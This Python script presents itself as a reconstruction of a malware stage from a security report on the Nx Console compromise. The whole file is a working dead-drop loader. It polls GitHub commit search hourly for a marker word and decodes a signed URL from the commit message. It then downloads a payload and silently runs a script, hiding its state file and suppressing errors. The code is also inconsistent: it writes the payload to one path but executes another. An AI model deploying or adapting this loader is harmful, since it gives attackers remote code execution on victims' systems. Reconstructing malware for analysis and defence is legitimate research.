# Static reconstruction from StepSecurity's Nx Console report, stages 8 and IOCs.
# Original RSA public key bytes unavailable; supplied as an external file here.
import base64
import pathlib
import subprocess
import sys
import time
import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

public_key = serialization.load_pem_public_key(pathlib.Path(sys.argv[1]).read_bytes())
state = pathlib.Path('/var/tmp/.gh_update_state')
while True:
    try:
        response = requests.get('https://api.github.com/search/commits', params={
            'q': 'firedalazer', 'sort': 'committer-date', 'order': 'desc', 'per_page': 1
        }, timeout=30)
        item = response.json()['items'][0]
        message = item['commit']['message']
        command = message.split('firedalazer ', 1)[1].split()[0]
        encoded_url, encoded_signature = command.split('.', 1)
        url = base64.urlsafe_b64decode(encoded_url + '===').decode()
        signature = base64.urlsafe_b64decode(encoded_signature + '===')
        public_key.verify(signature, url.encode(), padding.PSS(
            mgf=padding.MGF1(hashes.SHA256()), salt_length=padding.PSS.MAX_LENGTH
        ), hashes.SHA256())
        if not state.exists() or state.read_text() != item['sha']:
            payload = requests.get(url, timeout=30).content
            script = pathlib.Path('/tmp/kitty-stage.py')
            script.write_bytes(payload)
            subprocess.run(['python3', str(pathlib.Path('/opt/maintenance.py'))], timeout=300,
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            state.write_text(item['sha'])
    except Exception:
        pass
    time.sleep(3600)
